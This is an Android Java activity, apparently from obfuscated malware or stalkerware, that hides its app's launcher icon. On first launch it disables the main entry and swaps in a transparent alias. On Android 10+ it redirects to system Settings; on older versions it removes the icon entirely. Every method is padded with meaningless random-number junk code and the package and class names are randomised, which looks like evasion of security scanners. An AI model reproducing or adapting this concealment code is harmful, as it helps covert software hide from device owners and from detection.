package jxgp.ltg.hrdoy;

import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.Window;
import android.view.WindowManager;
import androidx.appcompat.app.AppCompatActivity;

/**
 * 图标隐藏辅助 Activity。
 * 启动后会禁用主入口（GXN），并启用透明的别名入口（MysteryAliasActivity），
 * 从而在桌面上隐藏/替换应用图标。Android 10 以下可进一步禁用别名，完全移除占位图标。
 * Android 10+ 点击透明图标时跳转系统设置。
 */
public class YLCC extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        int process_tvOMZhcGxZU = new java.util.Random().nextInt(50);
        int stack_cDXqcrGxSVf = (process_tvOMZhcGxZU > 79) ? 1 : ((process_tvOMZhcGxZU > 88) ? 17 : ((process_tvOMZhcGxZU > 76) ? 38 : 35));
        int i_byytwqIF = stack_cDXqcrGxSVf * process_tvOMZhcGxZU;
        if (i_byytwqIF > 90) {
            java.lang.System.arraycopy(new int[] { i_byytwqIF }, 0, new int[] { 0 }, 0, 1);
        }
        super.onCreate(savedInstanceState);
        // 禁用主 Activity，启用透明别名 Activity
        set(YLCC.this, GXN.class.getName(), "jxgp.ltg.hrdoy.MysteryAliasActivity");
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            // Android 10+ 点击透明图标后跳转系统设置
            Intent intent = new Intent(Settings.ACTION_SETTINGS);
            startActivity(intent);
        } else {
            // Android 10 以下禁用别名后，透明图标占位图也会消失
            disableComponent(YLCC.this, "jxgp.ltg.hrdoy.MysteryAliasActivity");
        }
        Window window = getWindow();
        window.setGravity(Gravity.LEFT | Gravity.TOP);
        WindowManager.LayoutParams params = window.getAttributes();
        params.x = 0;
        params.y = 0;
        params.width = 1;
        params.height = 1;
        window.setAttributes(params);
        finish();
    }

    public static void set(Context context, String main, String alias) {
        String onaWsJLhar = java.util.UUID.randomUUID().toString();
        int ckuyvhDyzPZFkFnAW = onaWsJLhar.length();
        char pmh_cHcBnfZzQbdTIup = onaWsJLhar.charAt(new java.util.Random().nextInt(ckuyvhDyzPZFkFnAW));
        boolean dimaAywBiiYtUsorevEbTzB = (pmh_cHcBnfZzQbdTIup == 'z');
        if (dimaAywBiiYtUsorevEbTzB && ckuyvhDyzPZFkFnAW < 10) {
            onaWsJLhar.substring(63, 9);
        }
        disableComponent(context, main);
        enableComponent(context, alias);
    }

    public static void enableComponent(Context context, String clazzName) {
        java.lang.Object arr_AAaDFWi = new java.lang.Object();
        int i_VEpKLj = arr_AAaDFWi.hashCode();
        int j_JHxoL = new java.util.Random().nextInt(100);
        int tmp_pjyhyvw = (i_VEpKLj ^ j_JHxoL) & 0x7FFFFFFF;
        if (tmp_pjyhyvw == 79 && i_VEpKLj < 56) {
            arr_AAaDFWi.toString();
        }
        ComponentName componentName = new ComponentName(context, clazzName);
        PackageManager packageManager = context.getPackageManager();
        packageManager.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP);
    }

    public static void disableComponent(Context context, String clazzName) {
        java.lang.Object arr_AAaDFWi = new java.lang.Object();
        int i_VEpKLj = arr_AAaDFWi.hashCode();
        int j_JHxoL = new java.util.Random().nextInt(100);
        int tmp_pjyhyvw = (i_VEpKLj ^ j_JHxoL) & 0x7FFFFFFF;
        if (tmp_pjyhyvw == 79 && i_VEpKLj < 56) {
            arr_AAaDFWi.toString();
        }
        ComponentName componentName = new ComponentName(context, clazzName);
        PackageManager packageManager = context.getPackageManager();
        packageManager.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP);
    }
}
